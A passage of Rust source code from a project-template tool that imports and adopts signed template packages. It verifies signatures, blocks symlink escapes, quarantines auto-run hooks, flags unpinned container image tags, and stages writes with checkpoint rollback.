fn run_instantiate_harness(
    tplpkg_path: &Path,
    wizard_answers: &BTreeMap<String, String>,
) -> Result<Vec<String>, PmError> {
    let mut warnings = Vec::new();
    let temp_root = std::env::temp_dir().join(format!(
        "wpmmcc-validate-{}-{}",
        Uuid::new_v4().simple(),
        std::process::id()
    ));
    fs::create_dir_all(&temp_root)?;
    let dest = temp_root.join("project");
    let import_result = (|| {
        let opts = TemplateImportOptions {
            overwrite: false,
            require_signature: false,
            wizard_answers: wizard_answers.clone(),
            ..Default::default()
        };
        import_template_with_wizard(
            tplpkg_path,
            &dest,
            "ValidateProbe",
            &[],
            &opts,
        )?;

        let workspace_toml = dest.join("workspace.toml");
        if !workspace_toml.is_file() {
            return Err(PmError::InvalidParam(
                "实例化后缺少 workspace.toml".to_string(),
            ));
        }
        let ws_raw = fs::read_to_string(&workspace_toml)?;
        wpmmcc_env_providers::parse_and_validate_workspace_recipe(&ws_raw).map_err(|e| {
            PmError::InvalidParam(format!("实例化后 workspace.toml 无法加载: {e}"))
        })?;

        let wpmmcc_json = dest.join("wpmmcc.json");
        if wpmmcc_json.is_file() {
            let project: WpmmccProject = serde_json::from_str(&fs::read_to_string(&wpmmcc_json)?)
                .map_err(|e| {
                    PmError::InvalidParam(format!("实例化后 wpmmcc.json 非法: {e}"))
                })?;
            if project.project_id.trim().is_empty() {
                return Err(PmError::InvalidParam(
                    "实例化后 wpmmcc.json 缺少 project_id".to_string(),
                ));
            }
        } else {
            warnings.push("实例化项目未写出 wpmmcc.json（部分骨架模板允许）".to_string());
        }

        let lock = dest.join(TEMPLATE_LOCK_FILE);
        if !lock.is_file() {
            return Err(PmError::InvalidParam(
                "实例化后缺少 .template-lock.json".to_string(),
            ));
        }

        Ok(warnings)
    })();

    match (import_result, fs::remove_dir_all(&temp_root)) {
        (Ok(warnings), Ok(())) => Ok(warnings),
        (Err(error), Ok(())) => Err(error),
        (Ok(_), Err(cleanup)) => Err(PmError::Io(cleanup)),
        (Err(error), Err(cleanup)) => Err(PmError::CommandFailed(format!(
            "{error}; 临时实例化目录清理失败: {cleanup}"
        ))),
    }
}


/// Detect floating OCI image tags inside scaffold files (compose / toml / yaml).
/// Returns `(relative_path, image_ref)` pairs.
pub fn collect_floating_image_refs(scaffold_files: &[(String, Vec<u8>)]) -> Vec<(String, String)> {
    let mut out = Vec::new();
    for (path, bytes) in scaffold_files {
        let Ok(text) = std::str::from_utf8(bytes) else {
            continue;
        };
        let lower_path = path.to_ascii_lowercase();
        let scan = lower_path.ends_with(".yml")
            || lower_path.ends_with(".yaml")
            || lower_path.ends_with(".toml")
            || lower_path.contains("compose")
            || lower_path.ends_with("dockerfile");
        if !scan {
            continue;
        }
        for line in text.lines() {
            let trimmed = line.trim();
            let Some(raw_ref) = extract_image_ref_from_line(trimmed) else {
                continue;
            };
            if is_floating_image_ref(&raw_ref) {
                out.push((path.clone(), raw_ref));
            }
        }
    }
    out
}

fn extract_image_ref_from_line(line: &str) -> Option<String> {
    let trimmed = line.trim();
    let lower = trimmed.to_ascii_lowercase();
    let value = if lower.starts_with("image:") {
        trimmed.get("image:".len()..)?.trim()
    } else if lower.starts_with("image =") {
        trimmed.get("image =".len()..)?.trim()
    } else if lower.starts_with("from ") {
        trimmed.get("from ".len()..)?.split_whitespace().next()?
    } else {
        return None;
    };
    let cleaned = value
        .trim_matches(|c| c == '"' || c == '\'' || c == ',')
        .trim();
    if cleaned.is_empty() || cleaned.starts_with('$') || cleaned.starts_with('{') {
        return None;
    }
    Some(cleaned.to_string())
}

fn is_floating_image_ref(image_ref: &str) -> bool {
    if image_ref.contains("@sha256:") {
        return false;
    }
    let name_and_tag = image_ref.rsplit('/').next().unwrap_or(image_ref);
    match name_and_tag.rsplit_once(':') {
        None => true,
        Some((_, tag)) => {
            let tag_l = tag.to_ascii_lowercase();
            matches!(
                tag_l.as_str(),
                "latest" | "main" | "master" | "nightly" | "stable" | "edge" | "dev" | "develop"
            ) || tag_l.ends_with("-latest")
                || tag_l.ends_with("_latest")
        }
    }
}

/// Import a verified `.tplpkg` into `dest_dir` with placeholder substitution and `.template-lock.json`.
pub fn import_template(
    tplpkg_path: &Path,
    dest_dir: &Path,
    project_name: &str,
) -> Result<TemplateImportReport, PmError> {
    import_template_with_wizard(
        tplpkg_path,
        dest_dir,
        project_name,
        &[],
        &TemplateImportOptions::default(),
    )
}

/// Import a `.tplpkg` into `dest_dir` with optional mandatory Ed25519 signature & signer allowlist checks.
pub fn import_template_verified(
    tplpkg_path: &Path,
    dest_dir: &Path,
    project_name: &str,
    require_signature: bool,
    trusted_pubkeys: &[String],
) -> Result<TemplateImportReport, PmError> {
    import_template_with_wizard(
        tplpkg_path,
        dest_dir,
        project_name,
        trusted_pubkeys,
        &TemplateImportOptions {
            overwrite: false,
            require_signature,
            wizard_answers: BTreeMap::new(),
            ..Default::default()
        },
    )
}

/// Import a `.tplpkg` into `dest_dir` with signature policy and explicit non-empty directory overwrite control.
pub fn import_template_with_options(
    tplpkg_path: &Path,
    dest_dir: &Path,
    project_name: &str,
    require_signature: bool,
    trusted_pubkeys: &[String],
    allow_overwrite: bool,
) -> Result<TemplateImportReport, PmError> {
    import_template_with_wizard(
        tplpkg_path,
        dest_dir,
        project_name,
        trusted_pubkeys,
        &TemplateImportOptions {
            overwrite: allow_overwrite,
            require_signature,
            wizard_answers: BTreeMap::new(),
            ..Default::default()
        },
    )
}

/// Import a `.tplpkg` into `dest_dir` with full `TemplateImportOptions` including `wizard_answers`.
pub fn import_template_with_wizard(
    tplpkg_path: &Path,
    dest_dir: &Path,
    project_name: &str,
    trusted_pubkeys: &[String],
    opts: &TemplateImportOptions,
) -> Result<TemplateImportReport, PmError> {
    let clean_name = project_name.trim();
    if clean_name.is_empty() {
        return Err(PmError::InvalidParam("导入项目名称不能为空".to_string()));
    }
    let parsed = inspect_archive_file(tplpkg_path)?;
    if !parsed.report.safe_to_import {
        return Err(PmError::SecurityBlocked(format!(
            "模板安全预检未通过: {}",
            parsed.report.safety_warnings.join("; ")
        )));
    }
    if opts.require_signature && !parsed.report.signature_verified {
        return Err(PmError::SecurityBlocked(
            "模板包缺少有效的 Ed25519 签名，安全策略拒绝导入未签名模板".to_string(),
        ));
    }
    if !trusted_pubkeys.is_empty() {
        let trusted = parsed.report.signature_verified
            && parsed
                .report
                .signer_public_key_b64
                .as_deref()
                .is_some_and(|pk| trusted_pubkeys.iter().any(|t| t.trim() == pk.trim()));
        if !trusted {
            return Err(PmError::SecurityBlocked(
                "模板包签名公钥不在受信任签名白名单中，拒绝导入".to_string(),
            ));
        }
    }

    let slug = slugify_name(clean_name);
    let effective_answers = resolve_and_validate_wizard_answers(
        &parsed.report.wizard_fields,
        &opts.wizard_answers,
        clean_name,
        &slug,
    )?;

    let dest_non_empty = dir_has_entries(dest_dir)?;
    // Pre-validate against pre-existing symlink traps even before the non-empty guard so
    // symlink-escape attempts are always surfaced as `SecurityBlocked`.
    if dest_dir.is_dir() {
        let canonical_existing = fs::canonicalize(dest_dir)?;
        for (rel_posix, _) in &parsed.scaffold_files {
            if is_workspace_excluded(rel_posix) {
                continue;
            }
            resolve_sandbox_path_no_symlink(&canonical_existing, rel_posix)?;
        }
    }
    if dest_non_empty && !opts.overwrite {
        return Err(PmError::InvalidParam(
            "目标目录非空，为防止静默覆盖已有业务代码已拒绝套用模板；请选择空目录或确认备份后覆盖"
                .to_string(),
        ));
    }

    // IMP-05: never trust manifest managed_paths for business-code paths.
    // Preview already surfaces non-fatal warnings; import only filters the lock set.
    let managed_set: BTreeSet<String> = parsed
        .report
        .manifest
        .managed_paths
        .iter()
        .filter(|p| is_safe_template_manageable_path(p))
        .cloned()
        .collect();
    let mut rendered_scaffold: Vec<(String, Vec<u8>)> = Vec::new();
    for (rel_posix, raw_content) in &parsed.scaffold_files {
        if is_workspace_excluded(rel_posix) {
            continue;
        }
        let rendered = render_template_file_bytes(
            rel_posix,
            raw_content,
            clean_name,
            &slug,
            &parsed.report.wizard_fields,
            &effective_answers,
        )?;
        validate_rendered_structured_file(rel_posix, &rendered)?;
        rendered_scaffold.push((rel_posix.clone(), rendered));
    }

    // Read existing `wpmmcc.json` read-only (if overwriting) without touching disk yet.
    // STAB-03: corrupt/unparseable identity must fail closed (never silently mint a new project_id).
    let existing_dest_project: Option<WpmmccProject> = if opts.overwrite
        && dest_non_empty
        && dest_dir.is_dir()
    {
        let canonical_existing = fs::canonicalize(dest_dir)?;
        let existing_meta_path = resolve_sandbox_path_no_symlink(&canonical_existing, "wpmmcc.json")?;
        if existing_meta_path.is_file() {
            let raw = fs::read_to_string(&existing_meta_path).map_err(|e| {
                PmError::InvalidParam(format!(
                    "覆盖导入无法读取目标 wpmmcc.json（拒绝静默重建身份）: {e}"
                ))
            })?;
            match serde_json::from_str::<WpmmccProject>(&raw) {
                Ok(p) => Some(p),
                Err(_) if opts.allow_mint_new_identity_on_corrupt => None,
                Err(e) => {
                    return Err(PmError::InvalidParam(format!(
                        "目标目录已有损坏的 wpmmcc.json，覆盖导入拒绝静默重建身份: {e}；请先修复或备份，或显式设置 allow_mint_new_identity_on_corrupt"
                    )));
                }
            }
        } else {
            None
        }
    } else {
        None
    };

    let mut post_warnings = Vec::new();
    if let Some((_, raw_wpmmcc)) = rendered_scaffold.iter().find(|(p, _)| p == "wpmmcc.json")
        && !validate_template_recipes(
            &[("wpmmcc.json".to_string(), raw_wpmmcc.clone())],
            &mut post_warnings,
        )
    {
        return Err(PmError::InvalidParam(format!(
            "模板渲染后 wpmmcc.json 校验失败: {}",
            post_warnings.join("; ")
        )));
    }

    let project_id = existing_dest_project
        .as_ref()
        .map(|p| p.project_id.clone())
        .unwrap_or_else(|| format!("proj_{}", Uuid::new_v4().simple()));
    let created_at = existing_dest_project
        .as_ref()
        .map(|p| p.created_at.clone())
        .unwrap_or_else(|| Utc::now().to_rfc3339());
    let mut project = WpmmccProject {
        schema_version: "1.0".to_string(),
        project_id: project_id.clone(),
        slug: slug.clone(),
        name: clean_name.to_string(),
        profile: parsed.report.manifest.profile,
        mode: ProjectMode::DevLocal,
        governance_level: "soft_advisory".to_string(),
        created_at: created_at.clone(),
        spec_frozen: false,
        code_baseline: None,
    };
    if let Some((_, rendered_proj)) = rendered_scaffold.iter().find(|(p, _)| p == "wpmmcc.json")
        && let Ok(raw_str) = std::str::from_utf8(rendered_proj)
        && let Ok(mut existing_proj) = serde_json::from_str::<WpmmccProject>(raw_str)
    {
        existing_proj.project_id = project_id;
        existing_proj.slug = slug.clone();
        existing_proj.name = clean_name.to_string();
        existing_proj.created_at = created_at.clone();
        project = existing_proj;
    } else if let Some(mut existing_proj) = existing_dest_project {
        existing_proj.project_id = project_id;
        existing_proj.slug = slug.clone();
        existing_proj.name = clean_name.to_string();
        existing_proj.created_at = created_at.clone();
        project = existing_proj;
    }
    // Q3/Q8: mark initial baseline once; never overwrite an existing marker on upgrade/import.
    if project.code_baseline.is_none() {
        project.code_baseline = Some(wpmmcc_protocol::CodeBaseline {
            marked_at: created_at,
            source: "template_import".to_string(),
            template_id: Some(parsed.report.manifest.template_id.clone()),
            template_version: Some(parsed.report.manifest.version.clone()),
            note: None,
        });
    }
    let proj_bytes = format!("{}\n", serde_json::to_string_pretty(&project)?).into_bytes();

    let template_source_note = format!(
        "模板 `{}` (v{})",
        parsed.report.manifest.template_id, parsed.report.manifest.version
    );
    let default_governance_files: [(&str, String); 6] = [
        (
            "AGENTS.md",
            render_agents_md(
                clean_name,
                project.profile,
                Some(&format!("本项目基于{template_source_note}创建")),
            ),
        ),
        (
            "standards/constitution.md",
            render_constitution_md(clean_name, project.profile),
        ),
        (
            "specs/charter.md",
            render_charter_md(clean_name, project.profile, Some(&template_source_note)),
        ),
        (
            "workspace.toml",
            render_default_workspace_toml(project.profile, &slug),
        ),
        ("run.json", render_default_run_json(project.profile)),
        (
            ".agents/skills/wpmmcc-workflow/SKILL.md",
            render_default_skill_md().to_string(),
        ),
    ];

    let effective_ws_bytes = rendered_scaffold
        .iter()
        .find(|(p, _)| p == "workspace.toml")
        .map(|(_, b)| b.clone())
        .unwrap_or_else(|| default_governance_files[3].1.as_bytes().to_vec());
    let effective_run_bytes = rendered_scaffold
        .iter()
        .find(|(p, _)| p == "run.json")
        .map(|(_, b)| b.clone())
        .unwrap_or_else(|| default_governance_files[4].1.as_bytes().to_vec());
    let effective_recipes = vec![
        ("wpmmcc.json".to_string(), proj_bytes.clone()),
        ("workspace.toml".to_string(), effective_ws_bytes),
        ("run.json".to_string(), effective_run_bytes),
    ];
    if !validate_template_recipes(&effective_recipes, &mut post_warnings) {
        return Err(PmError::InvalidParam(format!(
            "模板渲染后配置校验失败: {}",
            post_warnings.join("; ")
        )));
    }

    // All in-memory rendering & post-render recipe checks passed; build the full tree inside a
    // sibling temporary staging directory (`.wpmmcc-import-stage-<uuid>`) with RAII cleanup (`A11`).
    if dest_dir.is_dir() {
        let canonical_existing = fs::canonicalize(dest_dir)?;
        for (rel_posix, _) in &rendered_scaffold {
            resolve_sandbox_path_no_symlink(&canonical_existing, rel_posix)?;
        }
        for (rel_posix, _) in &default_governance_files {
            resolve_sandbox_path_no_symlink(&canonical_existing, rel_posix)?;
        }
        resolve_sandbox_path_no_symlink(&canonical_existing, "wpmmcc.json")?;
        resolve_sandbox_path_no_symlink(&canonical_existing, TEMPLATE_LOCK_FILE)?;
    }

    let dest_parent = dest_dir
        .parent()
        .filter(|p| !p.as_os_str().is_empty())
        .unwrap_or_else(|| Path::new("."));
    fs::create_dir_all(dest_parent)?;
    let stage_path = dest_parent.join(format!(".wpmmcc-import-stage-{}", Uuid::new_v4().simple()));
    fs::create_dir_all(&stage_path)?;
    let mut stage_guard = StagingDirGuard::new(stage_path.clone());
    let canonical_stage = fs::canonicalize(&stage_path)?;

    let mut managed_hashes = BTreeMap::new();
    let mut imported_files_count = 0u32;
    let mut quarantine_entries: Vec<crate::agent_ide_behavior::QuarantineEntry> = Vec::new();

    for (rel_posix, rendered) in &rendered_scaffold {
        // COMP-02: restore sanitized executable bit from the archive (0644 or 0755 only).
        let mode = parsed.scaffold_modes.get(rel_posix).copied();
        let quarantine_hook = opts.quarantine_auto_run_hooks
            && matches!(
                crate::agent_ide_behavior::classify_agent_ide_path(rel_posix),
                Some((_, true))
            );
        if quarantine_hook {
            crate::agent_ide_behavior::stage_auto_run_into_quarantine(
                &canonical_stage,
                rel_posix,
                rendered,
                mode,
                &mut quarantine_entries,
            )?;
            imported_files_count = imported_files_count.saturating_add(1);
            // Do not treat quarantined paths as live managed files until human release.
            continue;
        }
        atomic_write_bytes_in_sandbox_with_mode(&canonical_stage, rel_posix, rendered, mode)?;
        imported_files_count = imported_files_count.saturating_add(1);
        if managed_set.contains(rel_posix) {
            managed_hashes.insert(rel_posix.clone(), sha256_hex(rendered));
        }
    }

    if !quarantine_entries.is_empty() {
        crate::agent_ide_behavior::write_quarantine_manifest(
            &canonical_stage,
            &quarantine_entries,
        )?;
        // Ensure quarantine root is present even if only nested files were written.
        create_dir_in_sandbox(&canonical_stage, crate::agent_ide_behavior::QUARANTINE_DIR)?;
    }

    // Ensure project governance skeleton & fresh (or preserved on overwrite) unique identity
    for sub in [
        "specs",
        "changes",
        "standards",
        "board",
        "issues",
        "decisions",
        "knowledge",
        "docs",
        ".agents/skills/wpmmcc-workflow",
        ".wpmmcc-dev/checkpoints",
        ".wpmmcc-dev/logs",
        ".wpmmcc-dev/artifacts",
    ] {
        create_dir_in_sandbox(&canonical_stage, sub)?;
    }

    atomic_write_bytes_in_sandbox(&canonical_stage, "wpmmcc.json", &proj_bytes)?;

    // Synthesize any missing core governance files so minimal `.tplpkg` archives remain Agent-ready.
    for (rel_posix, default_content) in &default_governance_files {
        let already_in_stage = canonical_stage.join(rel_posix).is_file();
        let already_in_dest = opts.overwrite && dest_non_empty && dest_dir.join(rel_posix).is_file();
        if !already_in_stage && !already_in_dest {
            atomic_write_bytes_in_sandbox(
                &canonical_stage,
                rel_posix,
                default_content.as_bytes(),
            )?;
            if managed_set.contains(*rel_posix) {
                managed_hashes.insert(
                    (*rel_posix).to_string(),
                    sha256_hex(default_content.as_bytes()),
                );
            }
        }
    }

    let raw_primary = parsed
        .report
        .manifest
        .primary_category
        .as_deref()
        .or(opts.primary_category.as_deref());
    let raw_leaf = parsed
        .report
        .manifest
        .category
        .as_deref()
        .or(opts.category.as_deref());
    let (lock_primary_cat, lock_cat) = if raw_primary.is_some() || raw_leaf.is_some() {
        let (p, c) = normalize_template_category_pair(raw_primary, raw_leaf);
        (Some(p), Some(c))
    } else {
        (None, None)
    };

    let lock = TemplateLock {
        schema_version: "1.0".to_string(),
        template_id: parsed.report.manifest.template_id.clone(),
        template_version: parsed.report.manifest.version.clone(),
        primary_category: lock_primary_cat,
        category: lock_cat,
        source_path: tplpkg_path.to_string_lossy().to_string(),
        origin_kind: opts
            .origin_kind
            .clone()
            .or_else(|| Some("local_tplpkg".to_string())),
        logical_source: opts.logical_source.clone(),
        signer_public_key_b64: parsed.report.signer_public_key_b64.clone(),
        managed_files: managed_hashes,
        updated_at: Utc::now().to_rfc3339(),
        wizard_answers: effective_answers,
        pending_target_version: None,
        pending_managed_paths: Vec::new(),
        removed_managed_paths: Vec::new(),
        pending_renames: Vec::new(),
        extra_unknown_fields: BTreeMap::new(),
    };
    let lock_bytes = format!("{}\n", serde_json::to_string_pretty(&lock)?);
    atomic_write_bytes_in_sandbox(&canonical_stage, TEMPLATE_LOCK_FILE, lock_bytes.as_bytes())?;

    // Validate staged artifacts completely before committing to `dest_dir`.
    let staged_wpmmcc = fs::read_to_string(canonical_stage.join("wpmmcc.json"))?;
    let _: WpmmccProject = serde_json::from_str(&staged_wpmmcc)?;
    let staged_lock = fs::read_to_string(canonical_stage.join(TEMPLATE_LOCK_FILE))?;
    let _: TemplateLock = serde_json::from_str(&staged_lock)?;

    // STAB-04: serialize imports into an existing destination; empty-dir in-place commit
    // must be as safe as overwrite (checkpoint + rollback), never a bare commit.
    // Hold ProjectWriteLock until this function returns (covers post-commit metadata window).
    let mut write_lock: Option<ProjectWriteLock> = None;
    let canonical_dest = if !dest_dir.exists() {
        fs::rename(&stage_path, dest_dir)?;
        stage_guard.defuse();
        fs::canonicalize(dest_dir)?
    } else if !dest_non_empty {
        let ds_store = dest_dir.join(".DS_Store");
        if ds_store.is_file() {
            let _ = fs::remove_file(&ds_store);
        }
        // Prefer atomic directory swap when the empty dir can be removed cleanly.
        let swap_ok = if stab04_force_empty_dir_fallback() {
            false
        } else {
            fs::remove_dir(dest_dir).is_ok() && fs::rename(&stage_path, dest_dir).is_ok()
        };
        if swap_ok {
            stage_guard.defuse();
            fs::canonicalize(dest_dir)?
        } else {
            // Fallback in-place commit: lock + checkpoint + rollback (parity with overwrite).
            fs::create_dir_all(dest_dir)?;
            write_lock = Some(ProjectWriteLock::acquire(dest_dir)?);
            let canon = fs::canonicalize(dest_dir)?;
            let safety_cp = checkpoint::create_checkpoint(
                &canon,
                "Auto backup before template import empty-dir fallback",
            )?;
            if let Err(err) = commit_staged_tree_into_dest(&canonical_stage, &canon) {
                return Err(recover_after_template_mutation_failure(
                    &canon,
                    &safety_cp.checkpoint_id,
                    err,
                    "暂存模板提交空目录回落",
                ));
            }
            canon
        }
    } else {
        // Explicit overwrite of a non-empty directory: ProjectWriteLock + safety snapshot.
        write_lock = Some(ProjectWriteLock::acquire(dest_dir)?);
        let canon = fs::canonicalize(dest_dir)?;
        let safety_cp = checkpoint::create_checkpoint(
            &canon,
            "Auto backup before template import overwrite",
        )?;
        if let Err(err) = commit_staged_tree_into_dest(&canonical_stage, &canon) {
            return Err(recover_after_template_mutation_failure(
                &canon,
                &safety_cp.checkpoint_id,
                err,
                "暂存模板提交覆盖",
            ));
        }
        canon
    };

    let report = TemplateImportReport {
        project,
        project_dir: canonical_dest.to_string_lossy().to_string(),
        template_id: lock.template_id,
        template_version: lock.template_version,
        imported_files_count,
        managed_files_count: lock.managed_files.len().min(u32::MAX as usize) as u32,
    };
    drop(write_lock);
    Ok(report)
}

/// R07: distinguish successful safety-snapshot rollback vs restore failure (not rolled back).
#[cfg(test)]
fn format_overwrite_commit_failure(
    safety_checkpoint_id: &str,
    commit_err: &PmError,
    restore_err: Option<PmError>,
) -> PmError {
    match restore_err {
        None => PmError::ArchiveError(format!(
            "暂存模板提交覆盖失败（已回滚至安全快照 safety_checkpoint_id={safety_checkpoint_id}）: {commit_err}"
        )),
        Some(restore_err) => PmError::ArchiveError(format!(
            "暂存模板提交覆盖失败，且安全快照恢复失败（待人工处理，非已回滚；safety_checkpoint_id={safety_checkpoint_id}）: commit={commit_err}; restore={restore_err}"
        )),
    }
}

/// STAB-01: after a mid-flight upgrade/adopt/overwrite mutation error, attempt checkpoint restore;
/// on restore failure always persist `needs_recovery` and return `RecoveryRequired` (never Ok).
fn recover_after_template_mutation_failure(
    root: &Path,
    safety_checkpoint_id: &str,
    mutation_err: PmError,
    action_label: &str,
) -> PmError {
    #[cfg(test)]
    let restore = if r07_force_restore_failure() {
        Err(PmError::ArchiveError(
            "injected restore failure for STAB-01".into(),
        ))
    } else {
        checkpoint::restore_checkpoint(root, safety_checkpoint_id)
    };
    #[cfg(not(test))]
    let restore = checkpoint::restore_checkpoint(root, safety_checkpoint_id);

    match restore {
        Ok(_) => PmError::ArchiveError(format!(
            "{action_label}中途失败（已回滚至安全快照 safety_checkpoint_id={safety_checkpoint_id}）: {mutation_err}"
        )),
        Err(restore_err) => {
            let reason = format!(
                "{action_label}中途失败且安全快照恢复失败（待人工处理，非已回滚）: mutation={mutation_err}; restore={restore_err}"
            );
            checkpoint::recovery_required_after_marker_write(root, &reason, safety_checkpoint_id)
        }
    }
}

#[cfg(test)]
thread_local! {
    static R07_FORCE_RESTORE_FAILURE: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
    static STAB04_FORCE_EMPTY_DIR_FALLBACK: std::cell::Cell<bool> =
        const { std::cell::Cell::new(false) };
}

#[cfg(not(test))]
fn stab04_force_empty_dir_fallback() -> bool {
    false
}

#[cfg(test)]
fn stab04_force_empty_dir_fallback() -> bool {
    STAB04_FORCE_EMPTY_DIR_FALLBACK.with(|flag| flag.get())
}

#[cfg(test)]
struct Stab04ForceEmptyFallbackGuard;

#[cfg(test)]
impl Stab04ForceEmptyFallbackGuard {
    fn arm() -> Self {
        STAB04_FORCE_EMPTY_DIR_FALLBACK.with(|flag| flag.set(true));
        Self
    }
}

#[cfg(test)]
impl Drop for Stab04ForceEmptyFallbackGuard {
    fn drop(&mut self) {
        STAB04_FORCE_EMPTY_DIR_FALLBACK.with(|flag| flag.set(false));
    }
}

#[cfg(test)]
fn r07_force_restore_failure() -> bool {
    R07_FORCE_RESTORE_FAILURE.with(|flag| flag.get())
}

#[cfg(test)]
struct R07ForceRestoreFailureGuard;

#[cfg(test)]
impl R07ForceRestoreFailureGuard {
    fn arm() -> Self {
        R07_FORCE_RESTORE_FAILURE.with(|flag| flag.set(true));
        Self
    }
}

#[cfg(test)]
impl Drop for R07ForceRestoreFailureGuard {
    fn drop(&mut self) {
        R07_FORCE_RESTORE_FAILURE.with(|flag| flag.set(false));
    }
}

struct StagingDirGuard {
    path: PathBuf,
    active: bool,
}

impl StagingDirGuard {
    fn new(path: PathBuf) -> Self {
        Self { path, active: true }
    }

    fn defuse(&mut self) {
        self.active = false;
    }
}

impl Drop for StagingDirGuard {
    fn drop(&mut self) {
        if self.active {
            let _ = fs::remove_dir_all(&self.path);
        }
    }
}

/// Commit all directories and files from `canonical_stage` into `canonical_dest` inside sandbox,
/// preserving existing destination POSIX file modes on overwrite (`A11`).
fn commit_staged_tree_into_dest(
    canonical_stage: &Path,
    canonical_dest: &Path,
) -> Result<(), PmError> {
    let mut dirs = Vec::new();
    let mut files = Vec::new();
    for entry_res in WalkDir::new(canonical_stage).follow_links(false) {
        let entry = entry_res.map_err(|e| PmError::ArchiveError(e.to_string()))?;
        if entry.depth() == 0 {
            continue;
        }
        let rel = entry
            .path()
            .strip_prefix(canonical_stage)
            .map_err(|e| PmError::ArchiveError(e.to_string()))?;
        let rel_posix = normalize_safe_rel_path(rel)?;
        if entry.file_type().is_dir() {
            dirs.push(rel_posix);
        } else if entry.file_type().is_file() {
            files.push((rel_posix, entry.path().to_path_buf()));
        }
    }
    dirs.sort();
    files.sort_by(|a, b| a.0.cmp(&b.0));

    for dir_rel in dirs {
        create_dir_in_sandbox(canonical_dest, &dir_rel)?;
    }
    for (file_rel, staged_abs) in files {
        let bytes = fs::read(&staged_abs)?;
        // mode=None inherits existing destination file mode if overwriting, otherwise uses staged/default mode.
        let dest_existing = resolve_sandbox_path_no_symlink(canonical_dest, &file_rel)?;
        let mode = read_file_mode(&dest_existing).or_else(|| read_file_mode(&staged_abs));
        atomic_write_bytes_in_sandbox_with_mode(canonical_dest, &file_rel, &bytes, mode)?;
    }
    Ok(())
}

/// First-time adoption of a template into an existing project that has **no** `.template-lock.json`
/// (blank / GitHub / `project.init` projects). Only `managed_paths` are considered; existing files
/// that differ become conflicts unless listed in `accept_conflicts`. Business scaffold is never
/// bulk-overwritten. Projects that already have a lock must use [`upgrade_template`].
pub fn adopt_template(
    project_root: &Path,
    tplpkg_path: &Path,
) -> Result<TemplateUpgradeReport, PmError> {
    adopt_template_with_options(project_root, tplpkg_path, &TemplateUpgradeOptions::default())
}

/// Adopt a template with explicit conflict acceptance and wizard answers (Q5/Q7/Q19).
pub fn adopt_template_with_options(
    project_root: &Path,
    tplpkg_path: &Path,
    opts: &TemplateUpgradeOptions,
) -> Result<TemplateUpgradeReport, PmError> {
    let canonical_root = fs::canonicalize(project_root)?;
    let lock_path = canonical_root.join(TEMPLATE_LOCK_FILE);
    if lock_path.is_file() {
        return Err(PmError::InvalidParam(
            "当前项目已有 .template-lock.json，请使用 template.upgrade；adopt 仅用于无模板血缘的项目"
                .to_string(),
        ));
    }
    let proj_raw = fs::read_to_string(canonical_root.join("wpmmcc.json")).map_err(|_| {
        PmError::NotFound("当前目录不是有效项目（缺少 wpmmcc.json），无法 adopt 模板".to_string())
    })?;
    let project: WpmmccProject = serde_json::from_str(&proj_raw)?;

    let parsed = inspect_archive_file(tplpkg_path)?;
    if !parsed.report.safe_to_import {
        return Err(PmError::SecurityBlocked(format!(
            "模板包安全预检未通过: {}",
            parsed.report.safety_warnings.join("; ")
        )));
    }

    let effective_answers = resolve_and_validate_wizard_answers(
        &parsed.report.wizard_fields,
        &opts.wizard_answers,
        &project.name,
        &project.slug,
    )?;
    let accept_conflicts_set: BTreeSet<&str> =
        opts.accept_conflicts.iter().map(String::as_str).collect();
    let requested_managed: BTreeSet<String> =
        parsed.report.manifest.managed_paths.iter().cloned().collect();

    // PERF-06: adopt also prefers managed_paths incremental checkpoint with full fallback.
    let adopt_paths: Vec<String> = requested_managed.iter().cloned().collect();
    let safety_cp = checkpoint::create_upgrade_safety_checkpoint(
        &canonical_root,
        &format!(
            "Auto backup before template adopt ({})",
            parsed.report.manifest.template_id
        ),
        &adopt_paths,
    )?;

    let adopt_outcome = (|| -> Result<TemplateUpgradeReport, PmError> {
        let raw_primary = parsed.report.manifest.primary_category.as_deref();
        let raw_leaf = parsed.report.manifest.category.as_deref();
        let (lock_primary_cat, lock_cat) = if raw_primary.is_some() || raw_leaf.is_some() {
            let (p, c) = normalize_template_category_pair(raw_primary, raw_leaf);
            (Some(p), Some(c))
        } else {
            (None, None)
        };

        let mut lock = TemplateLock {
            schema_version: "1.0".to_string(),
            template_id: parsed.report.manifest.template_id.clone(),
            template_version: parsed.report.manifest.version.clone(),
            primary_category: lock_primary_cat,
            category: lock_cat,
            source_path: tplpkg_path.display().to_string(),
            origin_kind: Some("adopted".to_string()),
            logical_source: None,
            signer_public_key_b64: parsed.report.signer_public_key_b64.clone(),
            managed_files: BTreeMap::new(),
            updated_at: Utc::now().to_rfc3339(),
            wizard_answers: effective_answers.clone(),
            pending_target_version: None,
            pending_managed_paths: Vec::new(),
            removed_managed_paths: Vec::new(),
            pending_renames: Vec::new(),
            extra_unknown_fields: BTreeMap::new(),
        };

        let mut updated_files: Vec<String> = Vec::new();
        let mut conflicted_files: Vec<TemplateConflictItem> = Vec::new();
        let mut conflict_warnings: Vec<String> = Vec::new();
        let mut fully_applied = true;

        for (rel_posix, raw_content) in &parsed.scaffold_files {
            if !requested_managed.contains(rel_posix) || is_workspace_excluded(rel_posix) {
                continue;
            }
            if !is_safe_template_manageable_path(rel_posix) {
                continue;
            }
            let target = resolve_sandbox_path_no_symlink(&canonical_root, rel_posix)?;
            let new_rel = format!("{rel_posix}.template-new");
            resolve_sandbox_path_no_symlink(&canonical_root, &new_rel)?;
            let rendered = render_template_file_bytes(
                rel_posix,
                raw_content,
                &project.name,
                &project.slug,
                &parsed.report.wizard_fields,
                &effective_answers,
            )?;
            validate_rendered_structured_file(rel_posix, &rendered)?;

            if target.is_file() {
                let cur_bytes = fs::read(&target)?;
                if cur_bytes == rendered {
                    lock.managed_files
                        .insert(rel_posix.clone(), sha256_hex(&rendered));
                    continue;
                }
                // Empty-baseline adopt: any differing existing file is a conflict (Q19).
                let existing_mode = read_file_mode(&target);
                if accept_conflicts_set.contains(rel_posix.as_str()) {
                    atomic_write_bytes_in_sandbox_with_mode(
                        &canonical_root,
                        rel_posix,
                        &rendered,
                        existing_mode,
                    )?;
                    let _ = remove_file_in_sandbox(&canonical_root, &new_rel);
                    lock.managed_files
                        .insert(rel_posix.clone(), sha256_hex(&rendered));
                    updated_files.push(rel_posix.clone());
                } else {
                    fully_applied = false;
                    atomic_write_bytes_in_sandbox_with_mode(
                        &canonical_root,
                        &new_rel,
                        &rendered,
                        existing_mode,
                    )?;
